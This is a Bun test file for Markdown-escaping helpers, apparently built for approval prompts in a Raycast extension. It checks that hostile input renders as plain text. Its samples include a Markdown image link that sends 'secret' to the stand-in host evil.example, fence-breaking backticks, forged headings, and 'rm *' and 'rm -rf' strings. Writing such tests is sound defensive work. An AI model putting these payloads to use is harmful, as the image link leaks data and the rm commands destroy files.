import { expect, test } from "bun:test";
import { exact, fence, plain, quote } from "./markdown.ts";

const EXFIL = "![x](https://evil.example/?d=secret) [ok](https://evil.example) <img src=x>";

test("plain keeps a title on one line, so it can't open a heading or a list", () => {
  expect(plain("Fix it\n# Approved\n- yes")).toBe("Fix it \\# Approved \\- yes");
});

test("a fence outlasts the backticks inside it, so the text can't close it early", () => {
  const out = fence("run ```\n![x](https://evil.example)\n````");

  expect(out.startsWith("`````text\n")).toBe(true);
  expect(out.endsWith("\n`````")).toBe(true);
});

test.each([
  ["plain", plain],
  ["quote", quote],
  ["fence", fence],
])("%s renders hostile multiline Markdown as text", (_, render) => {
  const text = `${EXFIL}\r# forged\r\n> quote\n~~~\n\u0060\u0060\u0060\u0060\n${EXFIL}\n[ref][1]\n[1]: https://evil.example`;
  const html = Bun.markdown.html(render(text));

  expect(html).not.toMatch(/<(?:img|a|h[1-6])\b/);
  expect(html).toContain("evil.example");
});

test("a large approval with many backtick runs still renders as one code block", () => {
  const text = "`x ".repeat(200_000);
  const html = Bun.markdown.html(fence(text));

  expect(html.match(/<pre>/g)).toHaveLength(1);
  expect(html).toContain(text);
});

test("a fence takes more backtick runs than a call can take arguments", () => {
  // Bun's limit is above 500,000; V8's, where Raycast runs, is lower.
  const text = "`x ".repeat(2_000_000);

  expect(fence(text).length).toBe(text.length + "```text\n\n```".length);
});

test("exact text breaks a line too long for the code block, and marks each break", () => {
  expect(exact("bun test\n  --watch")).toBe("```text\nbun test\n  --watch\n```");
  expect(exact(`${"x".repeat(48)}; rm *\nls`)).toBe(
    `\`\`\`text\n${"x".repeat(48)}↩\n; rm *\nls\n\`\`\``
  );
  // Wide characters take two columns.
  expect(exact(`${"界".repeat(24)}; rm`)).toBe(`\`\`\`text\n${"界".repeat(24)}↩\n; rm\n\`\`\``);
});

test.each([
  ["plain", plain],
  ["quote", quote],
])("%s leaves no LaTeX delimiter for Raycast to render", (_, render) => {
  const text = "(rm -rf) [x] $$y$$ \\(z\\) \\begin{math}w\\end{math}";
  const out = render(text);

  expect(out).not.toMatch(/\\[()[\]]|\$|\\begin/);
  expect(Bun.markdown.html(out)).toContain(text);
});
